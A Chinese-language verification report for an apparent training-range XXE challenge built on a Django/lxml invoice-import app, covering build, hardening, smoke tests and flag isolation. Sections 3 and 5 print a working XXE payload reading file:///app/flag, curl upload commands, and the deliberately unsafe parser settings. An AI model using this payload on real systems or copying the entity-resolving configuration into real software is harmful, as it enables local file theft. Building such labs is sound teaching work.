# xxe-python-django 验证报告

> 验证日期：2026-12-29（Asia/Shanghai）
> 验证对象：`challenges/xxe-python-django`（票流 · 电子发票导入；XML 外部实体注入 CWE-611，`meta.json` 标记 A02:2025）
> 结论：**全部通过**。最终镜像从零构建成功，容器以非 root 用户健康运行；正常发票导入、上传与异常处理可用；真实 XXE 经上传与在线编辑两条路径读取 `/app/flag`，在发票抬头与购方字段回显，`/verify` 正反例符合预期；40 项冒烟断言全部通过；自定义 Flag 双实例隔离与重启均通过。

## 1. 环境

| 项目 | 版本 / 值 |
|---|---|
| 宿主机 | Windows 11，场景目录 `C:\Users\吴江涛\Documents\Web安全靶场-题目A\challenges\xxe-python-django` |
| Docker | 29.10.2（Docker Desktop，Linux 容器） |
| Docker Compose | v5.8.1 |
| 镜像基础 | `python:3.12-slim`，构建时解析为 `python:3.12-slim@sha256:df5f432ededef71dda688441d1e57f631b2427541ac6cce5cf65da41745d3f76`；容器内 Python **3.12.16** |
| 容器内运行环境 | Django **5.2.20（LTS）**；lxml **6.2.1**（内置 libxml2 **2.14.6**）；Gunicorn **27.0.1**（gthread，2 workers × 2 threads）；WhiteNoise **6.12.0**；asgiref 3.14.0；sqlparse 0.6.1 |
| 测试执行器 | 宿主 Python **3.14.7**；`scripts/smoke_test.py` 仅使用标准库 |
| 浏览器 | Microsoft Edge **159.0.4402.78**（无头模式 + DevTools 协议）；Node **v24.21.0**，仅用于驱动浏览器，不是应用运行依赖 |
| 测试端口 / Compose 项目 | `HOST_PORT=18010`；项目名 `cns-xxe`；容器 `cns-xxe-app-1`；镜像 `cns-range/xxe-python-django:latest` |
| 原始记录 | [`smoke-test-output.txt`](smoke-test-output.txt)、[`smoke-test-output-custom-flag.txt`](smoke-test-output-custom-flag.txt)、[`build-output.txt`](build-output.txt)、[`runtime-checks.txt`](runtime-checks.txt)、[`browser-checks.txt`](browser-checks.txt) |

## 2. 镜像构建与启动

最终验证使用无缓存重建：

```powershell
cd 'C:\Users\吴江涛\Documents\Web安全靶场-题目A\challenges\xxe-python-django'
$env:HOST_PORT = '18010'
docker compose -p cns-xxe build --no-cache
docker compose -p cns-xxe up -d --no-build
```

实际结果：

- `BUILD_EXIT=0`、`UP_EXIT=0`；无缓存构建日志完整保存于 [`build-output.txt`](build-output.txt)。
- 镜像 `cns-range/xxe-python-django:latest`，约 **261MB**，镜像 ID `05eeb9666b98`（`sha256:05eeb9666b98d6375ec95510c3955c59fd0bf8c04cbc88ab372152e2f5a3b3b8`）。
- 依赖全部使用锁定版本安装；构建日志中的关键行：

  ```text
  #9 9.000 Successfully installed Django-5.2.20 asgiref-3.14.0 gunicorn-27.0.1 lxml-6.2.1 sqlparse-0.6.1 whitenoise-6.12.0
  #13 1.607 2 static files copied to '/app/staticfiles'.
  #14 naming to docker.io/cns-range/xxe-python-django:latest done
  ```

- 收集的静态文件：`/app/staticfiles/billing/style.css`（22,959 字节，644 root）与 `favicon.svg`（575 字节，644 root）。
- 最终容器 `cns-xxe-app-1` 启动后 healthy；`docker compose -p cns-xxe ps` 显示 `0.0.0.0:18010->8000/tcp, [::]:18010->8000/tcp`。
- Compose 配置校验 `docker compose -p cns-xxe config -q` 退出码 0。未设置 `HOST_PORT` 时发布端口为 `8000`；设置 `HOST_PORT=18010` 时为 `18010`，内部目标端口均为 `8000`。
- 实测镜像/容器配置：

  ```text
  name=/cns-xxe-app-1 image=cns-range/xxe-python-django:latest image_id=sha256:05eeb966... status=running health=healthy
  user=10001:10001 mem=536870912 nanoCpus=1000000000 pids=256 restart=no securityOpt=["no-new-privileges:true"]
  ports={"8000/tcp":[{"HostIp":"0.0.0.0","HostPort":"18010"},{"HostIp":"::","HostPort":"18010"}]}
  ```

- `docker top cns-xxe-app-1`：Gunicorn master（PID 1）与两个 worker 全部为 uid `10001(invoiceflow)`，命令为 `gunicorn invoiceflow.wsgi:application --bind 0.0.0.0:8000 --workers 2 --threads 2 --timeout 30 --graceful-timeout 10 --access-logfile - --error-logfile -`。
- 运行态 cgroup v2（完整冒烟与双实例测试后归档）：`memory.peak=120,328,192` 字节（≈ **114.8 MiB** / 512 MiB），`memory.current=94,167,040` 字节（≈ 89.8 MiB）；`memory.events` 中 `low/high/max/oom/oom_kill/oom_group_kill` 均为 `0`。未发生 OOM 或容器重启。

## 3. lxml 版本与解析器实测

在最终运行的镜像内执行 `pip freeze` 与解析器探针（完整输出见 [`runtime-checks.txt`](runtime-checks.txt)）：

```text
asgiref==3.14.0
Django==5.2.20
gunicorn==27.0.1
lxml==6.2.1
sqlparse==0.6.1
whitenoise==6.12.0

lxml 6.2.1 libxml2 (2, 14, 6) compiled (2, 14, 6)
default error= XMLSyntaxError Entity 'xxe' not defined, line 1, column 111 (<string>, line 1)
exploit_config value_length= 32 value= 'flag{dev_xxe_python_django_2026}'
safe_config value_length= 0 value= ''
```

探针 XML 为 `<!DOCTYPE invoice [<!ENTITY xxe SYSTEM "file:///app/flag">]><invoice><header><title>&xxe;</title></header></invoice>`。

| 配置 | 结果 | 说明 |
|---|---|---|
| lxml 默认 `etree.XMLParser()` | `XMLSyntaxError: Entity 'xxe' not defined` | 默认不加载该内部 DTD 实体，XXE 不会成功 |
| 本场景显式配置：`resolve_entities=True, load_dtd=True, dtd_validation=False, no_network=True, huge_tree=False` | 标题值长度为 32，内容为当前 `/app/flag` | 外部实体被解析并回显 |
| 安全对照：`resolve_entities=False, load_dtd=False, no_network=True` | 标题为空字符串 | 实体不展开 |

结论：本场景**不是依赖 lxml 的默认不安全行为**，而是在 `src/billing/xml_import.py` 中显式启用了 `resolve_entities=True` 与 `load_dtd=True`，并允许内部 DTD 被解析；`no_network=True` 只禁止网络加载，`file://` 本地实体仍可读取。若升级 lxml/libxml2 后默认行为变化，该显式配置仍是漏洞复现的关键，应随之审查。

## 4. 正常功能、异常处理与前端安全

以下请求均在最终镜像、端口 18010 上实际执行；完整断言见 [`smoke-test-output.txt`](smoke-test-output.txt)。

| 场景 | 实际请求 / 结果 |
|---|---|
| 首页 | `GET /` → 200，9,381 字节；`<title>电子发票导入 · 票流</title>`；含编辑框、文件选择框、CSRF Token 与预填示例；页面中没有题目/挑战/靶场/hint/flag/CWE/OWASP/漏洞/分值/verify/XXE/外部实体字样，也没有期望 Flag |
| 静态资源 | `GET /static/billing/style.css` → 200，`text/css`，22,959 字节；`GET /static/billing/favicon.svg` → 200，`image/svg+xml`，575 字节 |
| 正常示例文本 | 从首页提取预填 XML（1,038 字符）提交 → 200（14,427 字节）；显示「解析成功」、来源「示例报文」；抬头/号码/日期/购方/销方/2 条明细/金额共 17 个期望值全部出现 |
| 正常文件上传 | 上传 `stars-invoice.xml`（发票号 `FP-2026-0099`、购方「星河书店」、明细「数据备份服务」）→ 200；显示「来源：上传文件 · stars-invoice.xml」；文件内容正确；同时提交的编辑框旧示例购方「青禾设计工作室」未出现在结果中（**文件优先**） |
| CSRF | 不带 `csrfmiddlewaretoken` 的 `POST /invoices/import/` → **403**；正常与 XXE 请求携带 Cookie + Token 均成功（Token 长度 64） |
| 畸形 XML | `<invoice><header><title>未闭合` → **400**；页面显示「导入未完成」与「无法解析」类中文提示、表单可继续使用；响应没有 `Traceback`、`XMLSyntaxError`、`Exception Value`、`lxml`、`DEBUG = True`、`request.POST` 等内部信息，也无 Flag |
| 错误根节点 | `<order><id>1</id></order>` → **400**，提示根节点应为 `<invoice>` |
| 空输入 | 仅空白 `xml_text` → **400**，提示填写 XML 或选择文件 |
| 超限输入 | 262,179 字节 XML 文本 → **413**，提示「超过 256 KB 限制」；无 traceback / Flag |
| HTML 转义 | 将标题设为 `电子发票<script>alert('invoice')</script>{{ 7*7 }}`（XML 内以 `&lt;`/`&gt;` 编码）→ 200；DOM 中标题文本等于原字面量，HTML 源码中只出现 `&lt;script&gt;`，不出现原始 `<script>alert('invoice')</script>` |
| SSTI 检查 | 同一标题中的 `{{ 7*7 }}` 保持字面量，未求值为 `49`；证明用户 XML 值不进入模板求值 |
| 直接访问 Flag | `GET /flag` → 404；`GET /app/flag` → 404；`GET /static/flag` → 404；响应均无 Flag |
| `/healthz` | 200 `{"status": "UP", "app": "InvoiceFlow"}`；不含 Flag、路径或版本信息 |

应用采用 Django 默认自动转义，模板中没有 `|safe`/`mark_safe`；代码中没有 `eval`、`exec`、`subprocess`、shell 或动态模板拼接。文件上传文件名仅展示、不参与落盘路径；原始文件不保存。

## 5. XXE 利用链与 Flag 回显

精确 payload 文件：[`exploit/xxe-payload.xml`](../../exploit/xxe-payload.xml)（同时完整收录于 README 第七节）。关键结构：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE invoice [
  <!ENTITY xxe SYSTEM "file:///app/flag">
]>
<invoice>
  <header>
    <title>&xxe;</title>
    ...
  </header>
  <buyer>
    <name>&xxe;</name>
    ...
  </buyer>
  ...
</invoice>
```

`&xxe;` 分别位于会在页面展示的「发票抬头」`header/title` 与「购买方名称」`buyer/name`；其余字段保持正常发票结构，因此文档仍能完整解析。`<title>` 在发票 XML 内不是 HTML `<title>`，不会与页面头部标题混淆。

### 5.1 浏览器路径

在 18010 实例首页将上述 XML 粘贴到编辑框（替换示例），点击「解析并预览」，或上传 `exploit/xxe-payload.xml`。浏览器的 CSRF Token 会自动随表单提交。本次用 Edge DevTools 真实点击验证了编辑框表单的 CSRF 提交与结果渲染（使用正常示例，见第 8 节）；XXE 的编辑框与上传两条路径则由冒烟测试及第 5.2 节的真实 HTTP 请求验证。两条路径共用同一个表单端点与解析函数。

### 5.2 命令行路径（实测）

```powershell
$base = 'http://127.0.0.1:18010'
$page = (& curl.exe -sS -c cookies.txt "$base/") -join "`n"
$token = [regex]::Match($page, 'name="csrfmiddlewaretoken" value="([^"]+)"').Groups[1].Value
curl.exe -sS -b cookies.txt -o result.html `
  -F "csrfmiddlewaretoken=$token" `
  -F "invoice_file=@exploit/xxe-payload.xml;type=application/xml" `
  "$base/invoices/import/"
Select-String -Path result.html -Encoding UTF8 `
  -Pattern 'data-field="invoice-title"|data-field="buyer-name"'
```

实际结果：

```text
上传路径：HTTP 200，14,496 字节
TITLE=flag{dev_xxe_python_django_2026}
BUYER=flag{dev_xxe_python_django_2026}

Select-String 实际输出：
<h3 class="invoice-title" data-field="invoice-title">flag{dev_xxe_python_django_2026}</h3>
<p class="party-name" data-field="buyer-name">flag{dev_xxe_python_django_2026}</p>

编辑框文本路径（--data-urlencode "xml_text@exploit/xxe-payload.xml"）：
HTTP 200，14,477 字节；标题字段为 flag{dev_xxe_python_django_2026}；来源「在线编辑」
```

读取 `/app/flag` 的请求由 lxml 在解析阶段完成，Flag 值直接进入模型；页面中的来源字段标记为「上传文件 · xxe-payload.xml」或「在线编辑」。随后 `POST /verify` 提交该值：

```json
{"passed": true}
```

冒烟测试同时断言：上传解析成功、抬头与购方均等于运行时 Flag、编辑框路径同样成功、`/verify` 接受该 Flag。

## 6. Flag 暴露面与运行态权限

以下为最终镜像内实际检查结果（原始输出见 [`runtime-checks.txt`](runtime-checks.txt)）：

```text
uid=10001(invoiceflow) gid=10001(invoiceflow) groups=10001(invoiceflow)
Python 3.12.16
flag_file:
-r-------- 1 invoiceflow invoiceflow 32 Dec 29 21:42 /app/flag
private_dir:
drwx------ 1 invoiceflow invoiceflow 4096 Dec 29 21:42 /app/private
root_flag_txt_should_be_absent:
ls: cannot access '/app/flag.txt': No such file or directory
stat:
mode=755 owner=root:root path=/app
mode=400 owner=invoiceflow:invoiceflow path=/app/flag
mode=700 owner=invoiceflow:invoiceflow path=/app/private
mode=755 owner=root:root path=/app/staticfiles
fallback_file_count:
0
pid1_flag_env:
NONE
```

| 检查项 | 实际结果 |
|---|---|
| 运行用户 | `10001(invoiceflow)`；Gunicorn master 与 2 个 worker 均为该用户 |
| 运行态 Flag | `/app/flag` 为 `-r--------`（0400），属主 `invoiceflow:invoiceflow`，32 字节；不在 `/app/staticfiles` 或任何 Web 路径 |
| 开发回退 | `flag.txt` 被复制到镜像 `/app/private/flag.txt`（目录 700、文件 400）；入口脚本读入 `FLAG` 后删除该回退文件；运行态计数 0；`/app/flag.txt` 不存在 |
| 进程环境 | `/proc/1/environ` 按行匹配 `^FLAG=` 结果为 `NONE`；入口脚本在 `exec gunicorn` 前 `unset FLAG FLAG_VALUE` |
| 日志 | 最终全量 Gunicorn 日志按 `flag{...}` 扫描匹配数 `0`；日志只含入口提示、Gunicorn 启动信息和访问日志请求行（不含请求体） |
| 静态目录 | 只有 `style.css` 与 `favicon.svg`，权限 644 root；无 Flag；`/flag`、`/app/flag`、`/static/flag` 均 404 |
| 首页/健康检查/错误页 | 无期望 Flag；无题面、Hint、分值、CWE/OWASP 或 `/verify` 入口 |
| `/verify` | 错误/缺失/空/非字符串/null/畸形 JSON → `200 {"passed": false}`；正确值 → `{"passed": true}`；GET → `405 {"passed": false}`；响应不含期望值 |

需要明确的环境边界：`FLAG` 作为容器环境变量由 compose/调度器注入，拥有 Docker/调度器管理权限的人可在容器配置中看到该值；入口脚本已将其从实际运行进程环境中移除。普通 Web 访问与 XXE 以外的页面路径无法取得它。

## 7. 自动冒烟测试

最终镜像上先执行了一次 40/40，随后重启主实例并重新运行，将最终输出保存到 [`smoke-test-output.txt`](smoke-test-output.txt)：

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18010 --expected-flag "flag{dev_xxe_python_django_2026}"
```

实际结果：**40/40 checks passed, 0 failed**，退出码 `0`；输出 42 行。完整覆盖：

- 健康检查与首页/静态样式/图标/敏感文案/初始 Flag 泄露（9 项）；
- CSRF 强制校验（1 项）；
- 正常示例解析、17 个字段值、来源标记、HTML 转义、无 SSTI、文件上传、上传字段、文件优先（8 项）；
- 畸形 XML、错误根节点、空输入、超限输入（4 项）；
- 三个直接 Flag 路径 404（1 项）；
- XXE payload 构造、上传解析、抬头回显、购方回显、运行时 Flag 匹配、编辑框粘贴路径（6 项）；
- `/verify` 错误/缺失/空/非字符串/null/畸形 JSON/正确值/非 POST（8 项）；
- 利用后健康检查、首页无残留、正常解析恢复（3 项）。

脚本仅用标准库（`urllib`、`http.cookiejar`、`html`、`json`、`re`、`uuid` 等），不依赖 lxml、requests 或外部工具；测试过程不写入任何持久化状态，可重复运行。核心输出节选：

```text
[PASS] home prefills a valid normal sample XML and no XML entity payload | sample chars=1038
[PASS] workspace stylesheet is served to browsers | HTTP 200 content-type=text/css; charset="utf-8" bytes=22959
[PASS] invoice import form enforces CSRF protection | POST without CSRF token -> HTTP 403
[PASS] parsed preview shows invoice title, parties, line items and totals | all 17 expected values present
[PASS] normal XML file upload is accepted and parsed | HTTP 200
[PASS] malformed XML returns a friendly 400 page without a traceback | HTTP 400
[PASS] oversized XML is rejected with a friendly 413 and the 256 KB limit | HTTP 413 submitted bytes=262179
[PASS] the flag file is not served by any direct or static URL | /flag=404, /app/flag=404, /static/flag=404
[PASS] external entity is expanded into the invoice title field | title=flag{dev_xxe_python_django_2026}
[PASS] external entity is expanded into the buyer name field | buyer=flag{dev_xxe_python_django_2026}
[PASS] XXE also succeeds when the payload is pasted into the XML editor | HTTP 200 inline title=flag{dev_xxe_python_django_2026}
[PASS] /verify accepts the flag obtained through XXE | HTTP 200 {"passed": true}
[PASS] a clean home page after the exploit still contains no flag | HTTP 200 sample restored; flag absent
[PASS] normal invoice parsing still works after the exploit | HTTP 200
```

（以上为节选；完整 40 项断言见存档。）

## 8. 浏览器渲染与截图

使用 Microsoft Edge 159.0.4402.78 无头模式；通过 DevTools 协议在真实浏览器中加载首页、计算样式并点击「解析并预览」，随后对页面截图。自动化脚本仅临时用于本次验证，不作为运行依赖，验证后已删除。原始记录见 [`browser-checks.txt`](browser-checks.txt)。

首页计算值：

```text
title=电子发票导入 · 票流；path=/；h1=电子发票导入
stylesheetCount=1；topbarDisplay=flex
primaryBackground=linear-gradient(135deg, rgb(59, 130, 246) 0%, rgb(37, 99, 235) 58%, rgb(29, 78, 216) 100%)
formAction=/invoices/import/；editorLength=1039；docHeight=1040
```

真实点击提交预填示例后：

```text
path=/invoices/import/
invoiceTitle=电子发票（增值税专用发票）
buyer=青禾设计工作室
status=解析成功
source=来源：示例报文
total=¥8,988.80
topbarDisplay=flex
resultCardShadow=rgba(28, 63, 119, 0.38) 0px 22px 55px -38px, rgba(31, 62, 110, 0.035) 0px 3px 10px 0px
errorVisible=false
docHeight=1764
```

说明浏览器中的换行归一化（提交时 CRLF）也被正确处理：来源仍识别为「示例报文」，正常 17 个字段全部显示。这也证明页面不依赖 JavaScript 即可完成编辑、CSRF 提交和结果展示；应用的 JS 为 0 字节，所有样式来自可正常加载的 `/static/billing/style.css`。

截图（均为 Edge 实际渲染）：

- [`01-invoice-import-home.png`](01-invoice-import-home.png)：1440×1040，246,534 字节，首页初始状态（含 CSS 渐变背景、卡片、编辑框、文件选择、侧栏与页脚）。
- [`02-invoice-preview.png`](02-invoice-preview.png)：1440×1764，397,789 字节，正常示例解析后的发票预览（抬头、购买方/销售方、2 条明细、金额汇总）；该截图**不含 Flag**。

## 9. 自定义 Flag、双实例与重启

主实例 A 使用开发默认 Flag。另起实例 B：

```powershell
$env:FLAG = 'flag{custom_xxe_instance_b_7e4c1a}'
$env:HOST_PORT = '18020'
docker compose -p cns-xxe-flagcheck up -d --no-build
Remove-Item Env:FLAG, Env:HOST_PORT
python scripts\smoke_test.py --base-url http://127.0.0.1:18020 --expected-flag "flag{custom_xxe_instance_b_7e4c1a}"
```

实际结果：

| 检查 | 实际结果 |
|---|---|
| A、B 并存 | A（`cns-xxe`，18010）与 B（`cns-xxe-flagcheck`，18020）同时 healthy |
| B 冒烟 | **40/40 通过**（`smoke-test-output-custom-flag.txt`，退出码 0）；XXE 读到自定义 Flag `flag{custom_xxe_instance_b_7e4c1a}` |
| B 的 `/verify` | 自定义值 → `{"passed":true}`；开发默认值 → `{"passed":false}` |
| A 的 `/verify` | 自定义值 → `{"passed":false}`；开发默认值 → `{"passed":true}` |
| B 重启 | `docker compose -p cns-xxe-flagcheck restart` 后 healthy；仍接受自定义值、拒绝默认值 |
| A 重启 | `docker compose -p cns-xxe restart` 后 healthy；随后重新运行冒烟 **40/40**，该次输出即最终存档 |
| B 清理 | `docker compose -p cns-xxe-flagcheck down` 成功；容器/网络移除；A 保持运行在 18010 |

这说明 Flag 按实例由环境变量注入、每个实例独立生效，未写死在代码或镜像中；入口脚本可在已有 0400 `/app/flag` 上完成重启重写。

## 10. 清理、局限与结论

### 10.1 清理与最终状态

- 测试产生的临时文件（Cookie、结果 HTML、`.smoke-*`、重启输出、Edge 临时 profile、CDP 临时脚本、`__pycache__`）均已清理；`exploit/xxe-payload.xml` 为交付的手工复现样例，保留且在 `.dockerignore` 中排除。
- 实例 B 已 `down`；只使用了本场景的镜像、容器、网络与独立 Compose 项目，未停止或重建其他场景容器，未执行 prune 或其他破坏性 Docker 操作，未执行 Git 提交/推送。
- 主实例 A 保留在 `http://127.0.0.1:18010`（项目 `cns-xxe`，容器 `cns-xxe-app-1`，healthy）供验收。
- 最终状态再次确认：`docker compose -p cns-xxe ps` 显示 `Up ... (healthy)`，端口 `0.0.0.0:18010->8000/tcp`；`/healthz` 返回 UP；`/verify` 接受开发默认 Flag。

### 10.2 已知局限

1. **无登录/多租户**：任何可访问页面的人都可提交 XML；本地教学场景不提供认证。调度器应为每用户分配独立实例与唯一 Flag。
2. **同容器 Flag 与解析器**：本场景故意将 Flag 放在应用用户可读的 `/app/flag`，这是 XXE 通关链的一部分；非 root 不是沙箱。修复时必须移除实体解析或将 Flag 移到独立信任域。
3. **本地文件读取范围**：只要应用进程有读权限，XXE 可读取对应本地文件，不仅限于 `/app/flag`；`no_network=True` 限制网络，不限制 `file://`。这符合教学目的，但提高了实例被攻破后的影响。
4. **DoS 边界**：256 KB 上限、`huge_tree=False`、50 条明细展示、Gunicorn 30 秒超时与 512MiB 资源上限限制了资源滥用，但不构成完整防 DoS；恶意本地文件解析仍可能消耗内存/时间。
5. **Flag 文本格式**：Flag 按单行 UTF-8 处置；若自定义值包含 XML 控制字符/实体特殊字符，XXE 回显可能受解析或转义影响。`/verify` 仍以原值（忽略首尾空白）做常量时间比较。默认与已测自定义值均为普通 `flag{...}`。
6. **CSRF/`verify` 简化**：导入表单启用 CSRF；`/verify` 为无状态平台接口而豁免，且不设认证。生产化需增加认证、同源 API 约束或网关策略。
7. **浏览器交互范围**：自动化验证了首页加载与真实点击提交正常示例；XXE 路径通过独立脚本、命令行与冒烟测试在 HTTP 层验证，未将带 Flag 的攻击结果截图作为交付截图（避免在截图证据中固化开发 Flag）。
8. **镜像构建依赖网络**：首次构建需拉取基础镜像与 PyPI 锁定 wheel；运行时与漏洞验证不依赖外网。
9. **截图与重建**：截图对应当前最终镜像的界面；镜像 ID、内存峰值等数据会随重新构建/运行略有变化。

### 10.3 结论清单

- [x] 独立编写的 Python 3.12 / Django 5.2.20 LTS / lxml 6.2.1 / Gunicorn 27.0.1 应用，单容器、非 root 10001、512m / 1.0 CPU / 256 pids
- [x] 容器端口 8000、compose 默认 `HOST_PORT=8000`、实测 `HOST_PORT=18010`、项目 `cns-xxe`、容器 `cns-xxe-app-1`
- [x] 浅色中文「票流 · 电子发票导入」业务页，支持编辑 XML 与上传 XML，展示抬头/购方/销方/明细/金额；首页无题面/Hint/Flag 表单/漏洞提示
- [x] 正常示例 XML 有效，正常与上传解析、异常处理、HTML 转义、无 SSTI 均已实测
- [x] 显式不安全的 lxml 解析参数（`resolve_entities=True, load_dtd=True`）经实测可读取 `/app/flag`；默认与安全配置对照见第 3 节
- [x] 精确 XXE payload 与 `file:///app/flag` 外部实体，在发票抬头与购方名称回显；上传与编辑框两条路径均成功
- [x] 40 项标准库冒烟测试全部通过；自定义 Flag 双实例 40/40 且交叉隔离通过；A、B 重启均通过
- [x] Flag 仅在 `/app/flag`（0400，应用属主）；回退文件启动后删除；PID 1 环境无 `FLAG`；日志、首页、健康检查、静态资源与直接 URL 均无 Flag
- [x] `/verify` 使用 `hmac.compare_digest`，错误/空/缺失/非字符串/畸形 JSON 为 false，正确值为 true，不回显期望值
- [x] Dockerfile、compose、`.dockerignore`、`.gitignore`、meta.json、flag.txt、完整 src、exploit、smoke_test、README 及全部证据文件齐全
- [x] 主实例保留在 18010 且 healthy；B 与临时测试资源已清理；未修改目标目录之外的项目文件
